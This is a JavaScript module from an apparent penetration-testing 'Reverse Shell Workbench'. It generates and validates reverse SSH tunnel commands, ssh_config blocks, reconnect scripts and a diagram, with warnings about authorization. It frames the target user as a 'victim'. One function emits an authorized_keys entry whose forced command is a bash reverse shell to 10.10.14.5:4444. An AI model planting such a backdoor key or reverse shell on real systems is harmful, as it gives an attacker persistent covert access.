/**
 * Reverse SSH tunnel builder and validation.
 *
 * This models the "reverse SSH" pattern: a target behind NAT opens an outbound
 * SSH session to a relay you control, then asks the relay to listen on a port
 * that forwards back to a service on the target (normally sshd on port 22).
 *
 * The builder produces an argv array and renders it with POSIX single-quote
 * escaping. It never disables host-key verification and never embeds keys.
 */

import { checkHost, checkPort } from './generator.js';

export function defaultSshState() {
  return {
    relay: {
      host: 'relay.example.com',
      port: '22',
      user: 'operator',
      identity: '~/.ssh/id_ed25519',
    },
    remote: { bind: '127.0.0.1', port: '2222' },
    target: { host: '127.0.0.1', port: '22' },
    victimUser: 'victim',
    options: {
      identitiesOnly: true,
      exitOnForwardFailure: true,
      serverAlive: true,
      compression: false,
      noShell: true,
      verbose: false,
      persistent: false,
    },
  };
}

function text(value) {
  return String(value ?? '').trim();
}

function boolean(value, fallback = false) {
  if (value === true || value === 'true') return true;
  if (value === false || value === 'false') return false;
  return fallback;
}

export function normalizeSshState(raw) {
  const base = defaultSshState();
  if (!raw || typeof raw !== 'object') return base;
  return {
    relay: {
      host: text(raw.relay?.host ?? base.relay.host).slice(0, 253),
      port: text(raw.relay?.port ?? base.relay.port).slice(0, 8),
      user: text(raw.relay?.user ?? base.relay.user).slice(0, 128),
      identity: text(raw.relay?.identity ?? base.relay.identity).slice(0, 512),
    },
    remote: {
      bind: text(raw.remote?.bind ?? base.remote.bind).slice(0, 253),
      port: text(raw.remote?.port ?? base.remote.port).slice(0, 8),
    },
    target: {
      host: text(raw.target?.host ?? base.target.host).slice(0, 253),
      port: text(raw.target?.port ?? base.target.port).slice(0, 8),
    },
    victimUser: text(raw.victimUser ?? base.victimUser).slice(0, 128),
    options: {
      identitiesOnly: boolean(raw.options?.identitiesOnly, base.options.identitiesOnly),
      exitOnForwardFailure: boolean(raw.options?.exitOnForwardFailure, base.options.exitOnForwardFailure),
      serverAlive: boolean(raw.options?.serverAlive, base.options.serverAlive),
      compression: boolean(raw.options?.compression, base.options.compression),
      noShell: boolean(raw.options?.noShell, base.options.noShell),
      verbose: boolean(raw.options?.verbose, base.options.verbose),
      persistent: boolean(raw.options?.persistent, base.options.persistent),
    },
  };
}

function quote(value) {
  return `'${String(value).replace(/'/g, `'\\''`)}'`;
}

export function shellQuote(value) {
  return quote(value);
}

function formatHost(host) {
  const value = text(host);
  return value.includes(':') && !value.startsWith('[') ? `[${value}]` : value;
}

export function formatHostPort(host, port) {
  const value = formatHost(host);
  return port ? `${value}:${port}` : value;
}

function destination(state) {
  const host = formatHost(state.relay.host);
  return state.relay.user ? `${state.relay.user}@${host}` : host;
}

/** Single-token form used after the -R flag on the command line. */
function remoteForwardCli(state) {
  return `${formatHostPort(state.remote.bind, state.remote.port)}:${formatHost(state.target.host)}:${state.target.port}`;
}

/** Two-argument form used by RemoteForward inside ssh_config. */
function remoteForwardConfig(state) {
  return `${formatHostPort(state.remote.bind, state.remote.port)} ${formatHostPort(state.target.host, state.target.port)}`;
}

export function checkBindAddress(value) {
  const bind = text(value);
  const out = { errors: [], warnings: [] };
  if (!bind) {
    out.errors.push('Remote bind address is required. Use 127.0.0.1 unless you intentionally need a wider listener.');
    return out;
  }
  if (/\s/.test(bind) || /[\u0000-\u001f\u007f]/.test(bind)) {
    out.errors.push('Remote bind address cannot contain spaces or control characters.');
    return out;
  }
  if (bind.startsWith('-')) out.errors.push('Remote bind address cannot start with a dash.');
  if (!/^[A-Za-z0-9._:*\-\[\]]+$/.test(bind)) {
    out.errors.push('Remote bind address contains characters that are not valid in an SSH bind specification.');
    return out;
  }
  if (bind === '0.0.0.0' || bind === '::' || bind === '*') {
    out.warnings.push('This bind is reachable beyond the relay. Confirm GatewayPorts, firewall rules and authorization before exposing it.');
  } else if (!['127.0.0.1', '::1', 'localhost'].includes(bind)) {
    out.warnings.push('A non-loopback bind may expose the forwarded service to the relay network. Prefer 127.0.0.1.');
  }
  return out;
}

function checkUser(value, label) {
  const user = text(value);
  const out = { errors: [], warnings: [] };
  if (!user) {
    out.errors.push(`${label} is required.`);
    return out;
  }
  if (/\s/.test(user) || /[\u0000-\u001f\u007f]/.test(user)) out.errors.push(`${label} cannot contain spaces or control characters.`);
  if (user.startsWith('-')) out.errors.push(`${label} cannot start with a dash.`);
  if (!/^[A-Za-z0-9._-]+$/.test(user)) out.errors.push(`${label} contains characters that are unusual for an account name.`);
  return out;
}

function checkIdentity(value) {
  const identity = text(value);
  const out = { errors: [], warnings: [] };
  if (!identity) return out;
  if (/[\u0000-\u001f\u007f]/.test(identity)) out.errors.push('Identity path contains control characters.');
  if (identity.startsWith('-')) out.errors.push('Identity path cannot start with a dash; ssh could parse it as an option.');
  if (identity.length > 512) out.errors.push('Identity path is too long.');
  return out;
}

/**
 * A destination/service port is not a local bind. Port 22 on the relay or the
 * target does not require listener privileges, so omit checkPort's privileged
 * warning while keeping its range and syntax checks.
 */
function checkServicePort(value, label) {
  const result = checkPort(value, label);
  return {
    errors: result.errors,
    warnings: result.warnings.filter((warning) => !warning.includes('below 1024')),
  };
}

export function validateSsh(raw) {
  const state = normalizeSshState(raw);
  const relayHost = checkHost(state.relay.host, 'Relay host');
  const relayPort = state.relay.port ? checkServicePort(state.relay.port, 'Relay SSH port') : { errors: [], warnings: [] };
  const relayUser = checkUser(state.relay.user, 'Relay user');
  const identity = checkIdentity(state.relay.identity);
  const bind = checkBindAddress(state.remote.bind);
  const remotePort = checkPort(state.remote.port, 'Remote forward port');
  const targetHost = checkHost(state.target.host, 'Target host');
  // 127.0.0.1 is the normal, correct target-side address for the target's own
  // sshd. Do not treat it like a callback address that must be routable.
  targetHost.warnings = targetHost.warnings.filter((warning) => !warning.includes('loopback'));
  const targetPort = checkServicePort(state.target.port, 'Target port');
  const victimUser = checkUser(state.victimUser, 'Victim SSH user');

  const errors = [
    ...relayHost.errors,
    ...relayPort.errors,
    ...relayUser.errors,
    ...identity.errors,
    ...bind.errors,
    ...remotePort.errors,
    ...targetHost.errors,
    ...targetPort.errors,
    ...victimUser.errors,
  ];
  const warnings = [
    ...relayHost.warnings,
    ...relayPort.warnings,
    ...bind.warnings,
    ...remotePort.warnings,
    ...targetHost.warnings,
    ...targetPort.warnings,
  ];

  const findings = [];
  const add = (severity, title, detail, fix = '') => findings.push({ severity, title, detail, fix });

  if (errors.length === 0) {
    if (/(^|\.)example\.(com|net|org)$/i.test(state.relay.host) || /\.invalid$/i.test(state.relay.host)) {
      add('warning', 'Relay host is an example', 'relay.example.com is a documentation name. Replace it with the host the target can actually reach before copying or running the command.', 'Set the relay host to your own reachable SSH server.');
    }
    if (!state.options.exitOnForwardFailure) {
      add('warning', 'Forward failure is not fatal', 'Without ExitOnForwardFailure, ssh can open a healthy-looking session with no reverse listener.', 'Enable ExitOnForwardFailure=yes so a failed bind ends the connection loudly.');
    }
    if (!state.options.serverAlive) {
      add('recommendation', 'Keepalives are disabled', 'NAT devices and firewalls often drop idle tunnels. A dead tunnel can look alive for hours.', 'Enable ServerAliveInterval and ServerAliveCountMax.');
    }
    if (!state.options.noShell) {
      add('recommendation', 'A remote shell is also requested', 'Without -N, ssh opens a shell on the relay in addition to the tunnel. That is unnecessary for a dedicated forward.', 'Enable the -N (tunnel only) option.');
    }
    if (state.options.verbose) {
      add('recommendation', 'Verbose logs can expose details', 'The -v output includes host names, key paths and connection diagnostics. Redact logs before sharing.', 'Disable -v outside troubleshooting.');
    }
    if (state.options.persistent) {
      add('recommendation', 'A reconnect loop will be generated', 'The script retries forever. In production, use a service manager with bounded retries and alerting.', 'Keep the loop for a lab; use systemd/launchd for production.');
    }
    if (state.options.compression) {
      add('recommendation', 'Compression is enabled', 'Compression is usually unnecessary on a modern network and can add a side channel.', 'Leave Compression off unless you measured a benefit.');
    }
    const bind = state.remote.bind;
    if (bind === '0.0.0.0' || bind === '::' || bind === '*') {
      add('warning', 'Remote bind is exposed beyond loopback', `The relay will listen on ${bind}:${state.remote.port}. Anyone who can reach that port may reach ${formatHostPort(state.target.host, state.target.port)} through the target's SSH session.`, 'Use 127.0.0.1 and connect from the relay, or place an authenticated proxy in front of the forward.');
    }
    if (Number(state.remote.port) < 1024) {
      add('warning', 'Remote port is privileged', 'Ports below 1024 may require privilege on the relay or be rejected by its sshd policy.', 'Use a high port and restrict access at the firewall.');
    }
    if (state.target.port === '22') {
      add('recommendation', 'You are forwarding the target SSH port', 'This assumes sshd is running on the target and allows the account you use. If it is not, -R is a tunnel, not a shell; use a reverse shell payload instead.', 'Confirm sshd, the account and the target firewall before relying on the connect-back command.');
    }
    add('recommendation', 'The relay must allow TCP forwarding', 'A server with AllowTcpForwarding no, PermitOpen restrictions or GatewayPorts restrictions will reject the forward. Check sshd policy on the relay.', 'Review `sshd -T` on the relay and keep the remote bind loopback when possible.');
    add('recommendation', 'This is an authorized-access tool', 'A reverse SSH tunnel bypasses inbound NAT; it does not create authorization. Use it only on systems you own or have explicit written permission to test.', 'Stop the tunnel and remove any key you added when the work is complete.');
  }

  const counts = { error: 0, warning: 0, recommendation: 0 };
  for (const finding of findings) counts[finding.severity] += 1;
  const blocking = errors.length;
  const status = blocking
    ? 'Blocking errors must be fixed'
    : counts.warning
      ? 'Review before use'
      : 'Ready to review';
  return { valid: blocking === 0, errors, warnings, findings, counts, blocking, status };
}

/** Build the ssh argv, a human explanation and the POSIX-quoted one-liner. */
export function buildSshInvocation(raw) {
  const state = normalizeSshState(raw);
  const args = [];
  const explanation = [];

  if (state.relay.port && state.relay.port !== '22') {
    args.push('-p', state.relay.port);
    explanation.push({ args: ['-p', state.relay.port], reason: `Connect to the relay's SSH service on TCP ${state.relay.port}.` });
  }
  if (state.relay.identity) {
    args.push('-i', state.relay.identity);
    explanation.push({ args: ['-i', state.relay.identity], reason: 'Use this private-key file for the relay. The path is stored, never the key.' });
  }
  if (state.options.identitiesOnly) {
    args.push('-o', 'IdentitiesOnly=yes');
    explanation.push({ args: ['-o', 'IdentitiesOnly=yes'], reason: 'Offer only the configured key, not every key in the agent.' });
  }
  if (state.options.exitOnForwardFailure) {
    args.push('-o', 'ExitOnForwardFailure=yes');
    explanation.push({ args: ['-o', 'ExitOnForwardFailure=yes'], reason: 'Abort if the relay cannot bind the remote port, instead of leaving a silent half-tunnel.' });
  }
  if (state.options.serverAlive) {
    args.push('-o', 'ServerAliveInterval=30');
    args.push('-o', 'ServerAliveCountMax=3');
    explanation.push({ args: ['-o', 'ServerAliveInterval=30'], reason: 'Send an SSH keepalive every 30 seconds so a dead path is detected.' });
    explanation.push({ args: ['-o', 'ServerAliveCountMax=3'], reason: 'Disconnect after three unanswered keepalives.' });
  }
  if (state.options.compression) {
    args.push('-o', 'Compression=yes');
    explanation.push({ args: ['-o', 'Compression=yes'], reason: 'Compress the SSH stream. Usually unnecessary; review the trade-off.' });
  }
  if (state.options.noShell) {
    args.push('-N');
    explanation.push({ args: ['-N'], reason: 'Do not run a remote shell. Keep the session only for the reverse forward.' });
  }
  if (state.options.verbose) {
    args.push('-v');
    explanation.push({ args: ['-v'], reason: 'Verbose diagnostics. Redact host, key and network details before sharing logs.' });
  }

  const spec = remoteForwardCli(state);
  args.push('-R', spec);
  explanation.push({
    args: ['-R', spec],
    reason: `Ask the relay to listen on ${formatHostPort(state.remote.bind, state.remote.port)} and forward each connection back to ${formatHostPort(state.target.host, state.target.port)} on the target side.`,
  });
  const dest = destination(state);
  args.push(dest);
  explanation.push({ args: [dest], reason: 'The relay SSH destination. It comes last so no value can be mistaken for another option.' });

  return {
    args,
    explanation,
    destination: dest,
    oneLiner: ['ssh', ...args].map(quote).join(' '),
    remoteForward: spec,
  };
}

function invokeWithPrefix(args, prefix) {
  const line = ['ssh', ...args].map(quote).join(' ');
  return `${prefix}${line}`;
}

export function buildConnectCommand(raw) {
  const state = normalizeSshState(raw);
  const bind = state.remote.bind;
  const relaySide = bind === '127.0.0.1' || bind === '::1' || bind === 'localhost';
  const wildcard = bind === '0.0.0.0' || bind === '::' || bind === '*';
  const host = relaySide ? '127.0.0.1' : wildcard ? state.relay.host : bind;
  const target = state.victimUser ? `${state.victimUser}@${formatHost(host)}` : formatHost(host);
  return ['ssh', '-p', state.remote.port, target].map(quote).join(' ');
}

export function buildSshScript(raw, { generatedAt = '' } = {}) {
  const state = normalizeSshState(raw);
  const invocation = buildSshInvocation(state);
  const lines = [
    '#!/bin/sh',
    '# Reverse Shell Workbench — reverse SSH tunnel',
    '# Run this on the target side (the machine behind NAT). The relay must',
    '# accept SSH and be allowed to open the requested remote forward.',
    '# Review this file before running. It contains no private keys or passphrases.',
    '#',
    `# Relay:  ${state.relay.user ? `${state.relay.user}@` : ''}${formatHostPort(state.relay.host, state.relay.port)}`,
    `# Listen: ${formatHostPort(state.remote.bind, state.remote.port)} on the relay`,
    `# Target: ${formatHostPort(state.target.host, state.target.port)} on this machine`,
    '#',
    'set -eu',
    'umask 077',
    '',
    'command -v ssh >/dev/null 2>&1 || {',
    '  printf \'%s\\n\' \'ssh is not installed or not in PATH.\' >&2',
    '  exit 127',
    '}',
    '',
  ];
  if (generatedAt) lines.splice(8, 0, `# Generated: ${generatedAt}`);
  if (state.options.persistent) {
    lines.push(
      'trap \'printf "\\nStopping reverse tunnel.\\n" >&2; exit 0\' INT TERM',
      'while :; do',
      invokeWithPrefix(invocation.args, '  '),
      '  printf \'%s\\n\' \'ssh exited; reconnecting in 5s (Ctrl-C to stop).\' >&2',
      '  sleep "${REVERSE_SHELL_RETRY_SECONDS:-5}"',
      'done',
    );
  } else {
    lines.push(invokeWithPrefix(invocation.args, 'exec '));
  }
  lines.push('');
  return lines.join('\n');
}

export function buildSshHostBlock(raw) {
  const state = normalizeSshState(raw);
  const lines = [
    '# Reverse SSH tunnel: target behind NAT → relay',
    'Host reverse-relay',
  ];
  if (state.relay.host) lines.push(`    HostName ${state.relay.host}`);
  if (state.relay.user) lines.push(`    User ${state.relay.user}`);
  if (state.relay.port && state.relay.port !== '22') lines.push(`    Port ${state.relay.port}`);
  if (state.relay.identity) {
    const identity = /[\s#]/.test(state.relay.identity)
      ? `"${state.relay.identity.replace(/"/g, '\\"')}"`
      : state.relay.identity;
    lines.push(`    IdentityFile ${identity}`);
  }
  if (state.options.identitiesOnly) lines.push('    IdentitiesOnly yes');
  if (state.options.exitOnForwardFailure) lines.push('    ExitOnForwardFailure yes');
  if (state.options.serverAlive) {
    lines.push('    ServerAliveInterval 30');
    lines.push('    ServerAliveCountMax 3');
  }
  if (state.options.compression) lines.push('    Compression yes');
  lines.push(`    RemoteForward ${remoteForwardConfig(state)}`);
  return `${lines.join('\n')}\n`;
}

export function buildSshShareHash(raw) {
  const state = normalizeSshState(raw);
  const params = new URLSearchParams();
  params.set('relay', state.relay.host);
  params.set('rport', state.relay.port);
  params.set('ruser', state.relay.user);
  params.set('rportfwd', state.remote.port);
  params.set('bind', state.remote.bind);
  params.set('target', state.target.host);
  params.set('tport', state.target.port);
  params.set('vuser', state.victimUser);
  return `#/ssh?${params.toString()}`;
}

export function sshStateFromQuery(searchParams, fallback) {
  const base = normalizeSshState(fallback);
  const get = (key) => searchParams?.get?.(key);
  return normalizeSshState({
    ...base,
    relay: {
      ...base.relay,
      host: get('relay') ?? base.relay.host,
      port: get('rport') ?? base.relay.port,
      user: get('ruser') ?? base.relay.user,
    },
    remote: {
      ...base.remote,
      bind: get('bind') ?? base.remote.bind,
      port: get('rportfwd') ?? base.remote.port,
    },
    target: {
      ...base.target,
      host: get('target') ?? base.target.host,
      port: get('tport') ?? base.target.port,
    },
    victimUser: get('vuser') ?? base.victimUser,
  });
}

export function buildAuthorizedKeysExample(host = '10.10.14.5', port = '4444') {
  const command = `bash -c 'bash -i >& /dev/tcp/${text(host)}/${text(port)} 0>&1'`;
  const escaped = command.replace(/\\/g, '\\\\').replace(/"/g, '\\"');
  return `command="${escaped}",no-agent-forwarding,no-port-forwarding,no-pty,no-user-rc,no-X11-forwarding ssh-ed25519 AAAA... replace-with-your-public-key`;
}

function xmlEscape(value) {
  return String(value ?? '').replace(/[&<>"']/g, (character) => ({
    '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;',
  }[character]));
}

function shorten(value, length = 28) {
  const textValue = String(value || '');
  return textValue.length > length ? `${textValue.slice(0, length - 1)}…` : textValue;
}

/**
 * Explanatory SVG: the target initiates the SSH session to the relay; the
 * operator connects to the relay's forwarded port. The dashed line is the
 * forwarding path carried inside the target's SSH transport.
 */
export function renderSshDiagram(raw) {
  const state = normalizeSshState(raw);
  const target = `${state.target.host}:${state.target.port}`;
  const relay = `${state.relay.host}:${state.relay.port || '22'}`;
  const listen = `${state.remote.bind}:${state.remote.port}`;
  return `<figure class="ssh-diagram">
    <div class="ssh-diagram-scroll">
      <svg viewBox="0 0 940 320" role="img" aria-labelledby="ssh-diagram-title ssh-diagram-desc">
        <title id="ssh-diagram-title">Reverse SSH tunnel path</title>
        <desc id="ssh-diagram-desc">The target opens an outbound SSH connection to the relay and requests a remote forward. The operator connects to the relay port, which is forwarded back to the target.</desc>
        <defs>
          <marker id="rsw-arrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse">
            <path d="M 0 0 L 10 5 L 0 10 z" class="diagram-arrowhead"></path>
          </marker>
        </defs>
        <rect x="24" y="94" width="230" height="132" rx="14" class="diagram-node target"></rect>
        <rect x="355" y="42" width="230" height="132" rx="14" class="diagram-node gateway"></rect>
        <rect x="686" y="94" width="230" height="132" rx="14" class="diagram-node client"></rect>
        <text x="48" y="122" class="diagram-node-tag">TARGET · behind NAT</text>
        <text x="48" y="148" class="diagram-node-title">${xmlEscape(shorten(state.target.host, 30))}</text>
        <text x="48" y="170" class="diagram-node-sub">${xmlEscape(target)}</text>
        <text x="48" y="196" class="diagram-node-sub">sshd or local service</text>
        <text x="379" y="70" class="diagram-node-tag">RELAY · reachable</text>
        <text x="379" y="96" class="diagram-node-title">${xmlEscape(shorten(state.relay.host, 30))}</text>
        <text x="379" y="118" class="diagram-node-sub">${xmlEscape(relay)}</text>
        <text x="379" y="144" class="diagram-node-sub">listen: ${xmlEscape(shorten(listen, 25))}</text>
        <text x="710" y="122" class="diagram-node-tag">OPERATOR</text>
        <text x="710" y="148" class="diagram-node-title">you</text>
        <text x="710" y="170" class="diagram-node-sub">ssh -p ${xmlEscape(state.remote.port)}</text>
        <text x="710" y="196" class="diagram-node-sub">${xmlEscape(shorten(state.victimUser, 24))}@relay</text>
        <path d="M 254 140 C 296 105, 316 92, 355 92" class="diagram-edge" marker-end="url(#rsw-arrow)"></path>
        <text x="58" y="74" class="diagram-edge-label">outbound SSH · initiated by target</text>
        <path d="M 686 176 C 650 160, 620 152, 585 152" class="diagram-edge" marker-end="url(#rsw-arrow)"></path>
        <text x="604" y="268" class="diagram-edge-label">operator connects to the relay</text>
        <path d="M 470 174 C 430 235, 330 238, 254 202" class="diagram-edge dashed" marker-end="url(#rsw-arrow)"></path>
        <text x="326" y="254" class="diagram-edge-label">remote forward → target</text>
        <text x="24" y="292" class="diagram-legend-text">Solid: SSH connection · Dashed: forwarding path inside it</text>
      </svg>
    </div>
    <figcaption>The target must reach the relay outbound. The operator connects to the relay's forwarded port; nothing needs to listen on the target's public interface.</figcaption>
  </figure>`;
}
